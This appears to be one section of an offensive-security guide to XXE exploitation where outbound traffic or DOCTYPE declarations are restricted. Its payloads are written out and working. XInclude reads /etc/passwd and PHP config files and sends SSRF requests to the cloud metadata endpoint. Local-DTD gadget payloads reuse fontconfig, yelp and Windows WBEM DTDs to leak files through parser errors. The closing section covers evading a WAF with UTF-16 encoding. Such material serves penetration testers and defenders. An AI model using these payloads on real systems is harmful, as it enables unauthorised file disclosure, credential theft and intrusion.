# Restricted Environments & Local-DTD Reuse

When you can't add a `DOCTYPE`, can't reach the internet, or `file://` logic won't
assemble in the internal subset — this is how you still win. Three pillars: **XInclude**
(no DOCTYPE), **local-DTD gadgets** (no OOB), and **encoding/well-formedness tricks**
(beat the parser/WAF at the byte level).

---

## 1. XInclude — when you control only one value

If the server builds the XML and you only control a sub-element, you can't declare
entities. **XInclude is a separate feature** that pulls external resources without a
DTD — as long as the parser has XInclude processing enabled (common in Xerces/libxml2
document pipelines and SOAP stacks)
([PortSwigger](https://portswigger.net/web-security/xxe)).

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

- `parse="text"` — return the resource as text (use for `/etc/passwd`, logs). Default
  `parse="xml"` requires the target to be well-formed XML, so it often fails on config
  files; prefer `text`.
- **Base64 a binary/source file** through XInclude (PHP):
  ```xml
  <xi:include parse="text"
    href="php://filter/convert.base64-encode/resource=/var/www/config.php"/>
  ```
- **SSRF** via XInclude: `href="http://169.254.169.254/latest/meta-data/"`.
- `xpointer` can select a fragment of an included XML doc:
  `<xi:include href="…" xpointer="xpointer(/*)"/>`.
- ⚑ XInclude needs the right namespace (`http://www.w3.org/2001/XInclude`). If one
  value is reflected but XInclude is off, you're stuck on that surface — look for
  another entry point.

## 2. Local-DTD gadgets — error-based with zero outbound traffic ★

The scenario: egress fully blocked (no OOB), but the app returns parser errors, and
the internal-subset rule (`04` §"hard rule") stops you declaring the error chain
directly.

**The trick** (Arseniy Sharoglazov; automated by GoSecure's `dtd-finder`): load a DTD
file **already on the server's disk** as a parameter entity, then **redefine** one of
the parameter entities that DTD declares. Redefining an entity that lives in an
*external* DTD relaxes the restriction, so your redefinition can contain the nested
error-based machinery
([PortSwigger](https://portswigger.net/web-security/xxe/blind)).

### Linux — fontconfig `fonts.dtd`

`/usr/share/xml/fontconfig/fonts.dtd` is present on most desktop/Linux images and
declares a `%constant` parameter entity used inside an element content model.
Redefining it lets us close that model, inject the chain, and re-balance:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
  <!ENTITY % constant 'aaa)>
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
    <!ELEMENT aa (bb'>
  %local_dtd;
]>
<r>x</r>
```

The `aaa)>` closes the original `(... %constant; ...)` content model; the trailing
`<!ELEMENT aa (bb` is re-closed by the `)` still sitting in `fonts.dtd`. The error
leaks `/etc/passwd` in the `FileNotFoundException` path.

### Linux — GNOME `docbookx.dtd`

`/usr/share/yelp/dtd/docbookx.dtd` (GNOME/yelp) declares `%ISOamsa` (an external
parameter entity reference). Redefine it:

```xml
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamsa 'aaa)>
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/&#x25;file;&#x27;>">
    &#x25;eval; &#x25;error;
    <!ENTITY test "aa'>
  %local_dtd;
]>
```

### Windows — WBEM `cim20.dtd`

`.NET`/MSXML targets: `C:\Windows\System32\wbem\xml\cim20.dtd` (and `wmi20.dtd`) ship
with Windows and expose redefinable entities (`%SuperClass`, `%DTDVersion`):

```xml
<!DOCTYPE r [
  <!ENTITY % local_dtd SYSTEM "file:///C:/Windows/System32/wbem/xml/cim20.dtd">
  <!ENTITY % SuperClass '>
    <!ENTITY &#x25; file SYSTEM "file:///C:/Windows/win.ini">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///x/&#x25;file;&#x27;>">
    &#x25;eval; &#x25;error; <!ENTITY test "'>
  %local_dtd;
]>
```

### Finding a usable local DTD

Probe candidates — a present, parseable DTD yields **no** error; a missing one errors:

```xml
<!DOCTYPE r [ <!ENTITY % d SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd"> %d; ]>
```

Common gadget files (full list and generators in GoSecure `dtd-finder`):

| OS / stack | Path | Entity to redefine |
|---|---|---|
| Linux (fontconfig) | `/usr/share/xml/fontconfig/fonts.dtd` | `%constant` |
| Linux (GNOME/yelp) | `/usr/share/yelp/dtd/docbookx.dtd` | `%ISOamsa` |
| Linux (various) | `/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd` | `%OMFCreator` |
| Windows (WBEM) | `C:\Windows\System32\wbem\xml\cim20.dtd` | `%SuperClass` |
| Windows (WMI) | `C:\Windows\System32\wbem\xml\wmi20.dtd` | `%ClassFlags` |

⚑ The exact closing token (`aaa)>` vs `'>` vs `>`) depends on *how* the entity is used
in that DTD version. When in doubt, let **`dtd-finder`** generate the gadget for the
precise file you confirmed on disk.

## 3. Encoding & well-formedness workarounds

- **UTF-16 / BOM:** re-encode the whole payload (`iconv -f UTF-8 -t UTF-16BE`) so a
  UTF-8-only WAF signature never matches, while the parser auto-detects UTF-16 from the
  BOM/first bytes. `UTF-7` and other charsets work on parsers that honor them.
- **CDATA wrapping:** if your exfiltrated/reflected data contains `<` or `&`, wrap it in
  `<![CDATA[ … ]]>` so the containing document stays well-formed. Build the wrapper via
  a parameter entity:
  ```xml
  <!ENTITY % wrap "<!ENTITY exfil '<![CDATA[%file;]]>'>">
  ```
- **Keep it well-formed:** a `DOCTYPE` with mismatched brackets, an unbalanced
  local-DTD redefinition, or a stray `&` aborts parsing *before* entities resolve.
  Balance every `<!ENTITY>`/`<!ELEMENT>` you open.
- **DOCTYPE placement:** some stacks reject a `DOCTYPE` that isn't immediately after the
  XML declaration; in SOAP/SAML try it just inside the first element, and try the
  CDATA-wrapped SOAP variant (`02` §2).

---

## Decision order under restriction

1. Can't add DOCTYPE (one value only) → **XInclude** (§1).
2. DOCTYPE OK, no egress, errors visible → **local-DTD gadget** (§2).
3. DOCTYPE OK, egress OK → OOB exfil (`04`).
4. WAF matching your bytes → **encoding bypass** (§3) + `06`.
5. Everything blocked, no errors → you may only have **SSRF-only** or DoS; reassess the
   parser (`06`) for any residual resolution.
